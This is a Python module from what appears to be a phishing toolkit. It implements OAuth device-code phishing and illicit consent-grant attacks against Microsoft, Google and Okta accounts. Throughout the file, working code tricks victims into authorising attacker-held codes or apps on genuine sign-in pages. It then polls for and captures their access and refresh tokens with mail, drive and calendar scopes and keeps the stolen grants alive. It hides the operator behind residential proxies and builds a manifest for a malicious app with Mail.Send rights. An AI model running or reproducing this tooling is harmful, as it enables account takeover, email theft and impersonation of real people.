"""OAuth2/OIDC protocol plumbing for token-first phishing paths.

Three live-IdP flows, all spoken directly over HTTPS form POSTs (endpoints
verified against Microsoft Learn / Google / Okta developer docs, Dec 2026):

* **Device authorization grant** (RFC 8628) — the victim signs in on the REAL
  IdP page (``microsoft.com/devicelogin`` / ``google.com/device`` /
  ``<tenant>.okta.com/activate``) and enters our user code. The polling loop
  receives access + refresh tokens. No lookalike domain, no proxy, no
  credential capture. Refresh tokens survive password resets.
* **Illicit consent grant** — operator-registered app, PKCE auth-code flow;
  the victim clicks Accept on the real consent screen. Redirect lands on the
  operator callback (landing ``/oauth/callback``) or is pasted back.
* **Refresh/revoke** — keep captured grants alive, and clean up on teardown.

Every network function accepts ``proxies`` (geo-matched residential egress)
and an injectable ``session``/``post`` for loopback tests.
"""
from __future__ import annotations

import base64
import datetime as dt
import hashlib
import json
import secrets
import time
import urllib.parse
from dataclasses import dataclass
from typing import Any, Callable

from ..util import UTC, log, proxies_dict, ua

DEVICE_GRANT = "urn:ietf:params:oauth:grant-type:device_code"

# First-party Microsoft public clients that support the device-code grant.
# (Operator-registered own apps are preferred — see generate_app_manifest.)
MICROSOFT_PRESETS: dict[str, dict[str, str]] = {
    "office": {
        "client_id": "d3590ed6-52b3-42af-a2aa-386d00a34241",
        "label": "Microsoft Office (first-party public client)",
    },
}

DEFAULT_SCOPES: dict[str, list[str]] = {
    "microsoft-device": ["openid", "profile", "offline_access",
                         "https://graph.microsoft.com/User.Read",
                         "https://graph.microsoft.com/Mail.Read"],
    "microsoft-consent": ["openid", "profile", "offline_access",
                          "https://graph.microsoft.com/User.Read",
                          "https://graph.microsoft.com/Mail.Read",
                          "https://graph.microsoft.com/Mail.Send",
                          "https://graph.microsoft.com/Calendars.ReadWrite",
                          "https://graph.microsoft.com/Files.ReadWrite.All"],
    "google-device": ["openid", "email", "profile",
                      "https://www.googleapis.com/auth/gmail.modify",
                      "https://www.googleapis.com/auth/calendar",
                      "https://www.googleapis.com/auth/drive"],
    "okta-device": ["openid", "profile", "offline_access"],
}


class OAuthError(RuntimeError):
    def __init__(self, error: str, description: str = "", status: int = 0) -> None:
        super().__init__(f"{error}: {description}" if description else error)
        self.error = error
        self.description = description
        self.status = status


@dataclass
class Provider:
    name: str                     # microsoft | google | okta
    tenant: str = "common"        # microsoft tenant alias/guid; okta auth-server id
    domain: str = ""              # okta cell domain e.g. acme.okta.com
    base_url: str = ""            # override (tests / sovereign clouds)

    def _base(self, default: str) -> str:
        return (self.base_url or default).rstrip("/")

    @property
    def device_endpoint(self) -> str:
        if self.name == "microsoft":
            return f"{self._base('https://login.microsoftonline.com')}/{self.tenant}/oauth2/v2.0/devicecode"
        if self.name == "google":
            return f"{self._base('https://oauth2.googleapis.com')}/device/code"
        if self.name == "okta":
            return f"{self._base('https://' + self.domain)}/oauth2/{self.tenant}/v1/device/authorize"
        raise ValueError(f"unknown provider {self.name!r}")

    @property
    def token_endpoint(self) -> str:
        if self.name == "microsoft":
            return f"{self._base('https://login.microsoftonline.com')}/{self.tenant}/oauth2/v2.0/token"
        if self.name == "google":
            return f"{self._base('https://oauth2.googleapis.com')}/token"
        if self.name == "okta":
            return f"{self._base('https://' + self.domain)}/oauth2/{self.tenant}/v1/token"
        raise ValueError(f"unknown provider {self.name!r}")

    @property
    def authorize_endpoint(self) -> str:
        if self.name == "microsoft":
            return f"{self._base('https://login.microsoftonline.com')}/{self.tenant}/oauth2/v2.0/authorize"
        if self.name == "google":
            return f"{self._base('https://accounts.google.com')}/o/oauth2/v2/auth"
        if self.name == "okta":
            return f"{self._base('https://' + self.domain)}/oauth2/{self.tenant}/v1/authorize"
        raise ValueError(f"unknown provider {self.name!r}")

    @property
    def revoke_endpoint(self) -> str:
        if self.name == "microsoft":
            return f"{self._base('https://login.microsoftonline.com')}/{self.tenant}/oauth2/v2.0/revoke"
        if self.name == "google":
            return f"{self._base('https://oauth2.googleapis.com')}/revoke"
        if self.name == "okta":
            return f"{self._base('https://' + self.domain)}/oauth2/{self.tenant}/v1/revoke"
        raise ValueError(f"unknown provider {self.name!r}")

    @property
    def graph_base(self) -> str:
        return f"{self._base('https://graph.microsoft.com')}/v1.0"


def make_provider(name: str, *, tenant: str = "common", domain: str = "",
                  base_url: str = "") -> Provider:
    name = (name or "microsoft").lower()
    if name == "okta":
        if not domain and not base_url:
            raise ValueError("--okta-domain is required for the okta provider (e.g. acme.okta.com)")
        if (tenant or "default") == "common":
            tenant = "default"
    if name not in ("microsoft", "google", "okta"):
        raise ValueError(f"provider must be microsoft|google|okta, got {name!r}")
    return Provider(name=name, tenant=tenant or ("default" if name == "okta" else "common"),
                    domain=domain, base_url=base_url)


def _post(url: str, data: dict[str, str], *, proxies: str | dict | None = None,
          timeout: float = 25.0, session: Any = None) -> tuple[int, dict[str, Any]]:
    import requests

    px = proxies_dict(proxies) if isinstance(proxies, str) else proxies
    poster = (session.post if session is not None else requests.post)
    r = poster(url, data=data, timeout=timeout, proxies=px,
               headers={"User-Agent": ua(), "Accept": "application/json"})
    try:
        payload = r.json()
    except Exception:
        payload = {"raw": (r.text or "")[:500]}
    if not isinstance(payload, dict):
        payload = {"raw": str(payload)[:500]}
    return int(r.status_code), payload


def _err(payload: dict[str, Any], status: int) -> OAuthError:
    return OAuthError(str(payload.get("error") or f"http_{status}"),
                      str(payload.get("error_description") or payload.get("error_message") or ""), status)


def _expiry(payload: dict[str, Any]) -> str | None:
    try:
        secs = int(payload.get("expires_in") or 0)
    except (TypeError, ValueError):
        return None
    if not secs:
        return None
    return (dt.datetime.now(UTC) + dt.timedelta(seconds=secs)).isoformat(timespec="seconds")


def normalize_token(payload: dict[str, Any], provider: Provider, client_id: str,
                    scopes: list[str]) -> dict[str, Any]:
    claims = parse_id_token_claims(str(payload.get("id_token") or ""))
    return {
        "provider": provider.name, "client_id": client_id,
        "tenant": provider.tenant, "scopes": payload.get("scope") or " ".join(scopes),
        "access_token": str(payload.get("access_token") or ""),
        "refresh_token": str(payload.get("refresh_token") or ""),
        "id_token": str(payload.get("id_token") or ""),
        "token_type": str(payload.get("token_type") or "Bearer"),
        "expires_at": _expiry(payload),
        "claims": claims,
    }


def parse_id_token_claims(id_token: str) -> dict[str, Any]:
    """Decode (do NOT verify) id_token claims — display/attribution only."""
    parts = (id_token or "").split(".")
    if len(parts) != 3:
        return {}
    try:
        seg = parts[1] + "=" * (-len(parts[1]) % 4)
        return json.loads(base64.urlsafe_b64decode(seg))
    except Exception:
        return {}


# --------------------------------------------------------------------------- device code
def request_device_code(provider: Provider, client_id: str, scopes: list[str], *,
                        proxies: str | None = None, session: Any = None) -> dict[str, Any]:
    data = {"client_id": client_id, "scope": " ".join(scopes)}
    status, payload = _post(provider.device_endpoint, data, proxies=proxies, session=session)
    if status >= 400 or not payload.get("device_code"):
        raise _err(payload, status)
    verification = (payload.get("verification_uri") or payload.get("verification_url") or "")
    complete = payload.get("verification_uri_complete") or verification
    return {
        "device_code": str(payload["device_code"]),
        "user_code": str(payload.get("user_code") or ""),
        "verification_uri": verification or complete,
        "verification_uri_complete": complete,
        "expires_in": int(payload.get("expires_in") or 900),
        "interval": max(1, int(payload.get("interval") or 5)),
        "message": str(payload.get("message") or ""),
        "raw": payload,
    }


def poll_once(provider: Provider, client_id: str, device_code: str, *,
              client_secret: str = "", proxies: str | None = None,
              session: Any = None) -> tuple[str, dict[str, Any]]:
    """One token poll. Returns (state, payload) with state in
    pending|slow_down|complete|denied|expired|error."""
    data = {"client_id": client_id, "device_code": device_code,
            "grant_type": DEVICE_GRANT}
    if client_secret:
        data["client_secret"] = client_secret
    _, payload = _post(provider.token_endpoint, data, proxies=proxies, session=session)
    # HTTP status intentionally ignored: pending is a 400/428 on most IdPs.
    if payload.get("access_token"):
        return "complete", normalize_token(payload, provider, client_id, [])
    err = str(payload.get("error") or "")
    if err == "authorization_pending":
        return "pending", payload
    if err == "slow_down":
        return "slow_down", payload
    if err in ("authorization_declined", "access_denied"):
        return "denied", payload
    if err in ("expired_token", "invalid_grant"):
        return "expired", payload
    return "error", payload


def await_device_token(provider: Provider, client_id: str, device_code: str, *,
                       interval: int = 5, expires_in: int = 900,
                       client_secret: str = "", proxies: str | None = None,
                       session: Any = None, timeout: float | None = None,
                       sleep: Callable[[float], None] = time.sleep,
                       on_poll: Callable[[str, dict[str, Any]], None] | None = None) -> dict[str, Any]:
    """Poll until tokens arrive, the user declines, or the code expires."""
    deadline = time.time() + min(float(expires_in), float(timeout)) if timeout else time.time() + float(expires_in)
    wait = max(1, int(interval))
    while True:
        state, payload = poll_once(provider, client_id, device_code,
                                   client_secret=client_secret, proxies=proxies, session=session)
        if on_poll:
            on_poll(state, payload)
        if state == "complete":
            return payload
        if state == "denied":
            raise OAuthError("authorization_declined", "user declined the device authorization")
        if state == "expired":
            raise OAuthError("expired_token", "device code expired before sign-in completed")
        if state == "error":
            raise _err(payload, 400)
        if state == "slow_down":
            wait += 5
        if time.time() >= deadline:
            raise OAuthError("expired_token", "polling timed out before sign-in completed")
        sleep(wait)


# --------------------------------------------------------------------------- auth code + PKCE (consent)
def pkce_pair() -> tuple[str, str]:
    verifier = base64.urlsafe_b64encode(secrets.token_bytes(32)).decode().rstrip("=")
    challenge = base64.urlsafe_b64encode(
        hashlib.sha256(verifier.encode()).digest()).decode().rstrip("=")
    return verifier, challenge


def build_consent_url(provider: Provider, client_id: str, redirect_uri: str,
                      scopes: list[str], state: str, code_challenge: str, *,
                      login_hint: str = "") -> str:
    params: dict[str, str] = {
        "client_id": client_id, "response_type": "code",
        "redirect_uri": redirect_uri, "scope": " ".join(scopes),
        "state": state, "code_challenge": code_challenge,
        "code_challenge_method": "S256",
    }
    if provider.name == "microsoft":
        params["response_mode"] = "query"
        params["prompt"] = "consent"
    elif provider.name == "google":
        params["access_type"] = "offline"
        params["prompt"] = "consent"
    elif provider.name == "okta":
        params["nonce"] = secrets.token_urlsafe(16)
    if login_hint:
        params["login_hint"] = login_hint
    return provider.authorize_endpoint + "?" + urllib.parse.urlencode(params)


def exchange_auth_code(provider: Provider, client_id: str, code: str, redirect_uri: str, *,
                       code_verifier: str = "", client_secret: str = "",
                       scopes: list[str] | None = None, proxies: str | None = None,
                       session: Any = None) -> dict[str, Any]:
    data = {"client_id": client_id, "code": code, "redirect_uri": redirect_uri,
            "grant_type": "authorization_code"}
    if code_verifier:
        data["code_verifier"] = code_verifier
    if client_secret:
        data["client_secret"] = client_secret
    if scopes:
        data["scope"] = " ".join(scopes)
    status, payload = _post(provider.token_endpoint, data, proxies=proxies, session=session)
    if status >= 400 or not payload.get("access_token"):
        raise _err(payload, status)
    return normalize_token(payload, provider, client_id, scopes or [])


def exchange_refresh(provider: Provider, client_id: str, refresh_token: str, *,
                     scopes: list[str] | None = None, client_secret: str = "",
                     proxies: str | None = None, session: Any = None) -> dict[str, Any]:
    data = {"client_id": client_id, "refresh_token": refresh_token,
            "grant_type": "refresh_token"}
    if scopes:
        data["scope"] = " ".join(scopes)
    if client_secret:
        data["client_secret"] = client_secret
    status, payload = _post(provider.token_endpoint, data, proxies=proxies, session=session)
    if status >= 400 or not payload.get("access_token"):
        raise _err(payload, status)
    out = normalize_token(payload, provider, client_id, scopes or [])
    if not out["refresh_token"]:
        out["refresh_token"] = refresh_token  # IdP did not rotate; old grant still valid
    return out


def revoke_token(provider: Provider, client_id: str, token_value: str, *,
                 client_secret: str = "", proxies: str | None = None,
                 session: Any = None) -> dict[str, Any]:
    data = {"client_id": client_id, "token": token_value, "token_type_hint": "refresh_token"}
    if client_secret:
        data["client_secret"] = client_secret
    status, payload = _post(provider.revoke_endpoint, data, proxies=proxies, session=session)
    return {"status": status, "ok": status < 400, "response": payload}


# --------------------------------------------------------------------------- app manifest
def generate_app_manifest(name: str = "SEF TokenOps", *, redirect_uri: str = "",
                          audience: str = "AzureADandPersonalMicrosoftAccount") -> dict[str, Any]:
    """Importable Entra app-registration manifest for an operator-owned consent app.

    Public-client redirect URIs cover the nativeclient paste-back flow; add the
    operator landing callback (``--redirect_uri``) for server-side capture.
    """
    redirects = ["https://login.microsoftonline.com/common/oauth2/nativeclient", "http://localhost"]
    entry: dict[str, Any] = {"uri": redirect_uri, "type": "web"} if redirect_uri else None
    manifest: dict[str, Any] = {
        "displayName": name,
        "signInAudience": audience,
        "web": {"redirectUris": [], "implicitGrantSettings": {"enableIdTokenIssuance": False,
                                                              "enableAccessTokenIssuance": False}},
        "spa": {"redirectUris": []},
        "publicClient": {"redirectUris": redirects},
        "requiredResourceAccess": [{
            "resourceAppId": "00000003-0000-0000-c000-000000000000",  # Microsoft Graph
            "resourceAccess": [
                {"id": "e1fe6dd8-ba31-4d61-89e7-88639da4683d", "type": "Scope"},   # User.Read
                {"id": "82a7be87-5cab-43ea-9efa-9dc9d13f1c68", "type": "Scope"},   # Mail.Read
                {"id": "37f7f235-527c-413b-9ad3-4ee6d3340ca0", "type": "Scope"},   # Mail.Send
            ],
        }],
        "oauth2AllowImplicitFlow": False,
    }
    if entry:
        manifest["web"]["redirectUris"].append(entry)
    return manifest
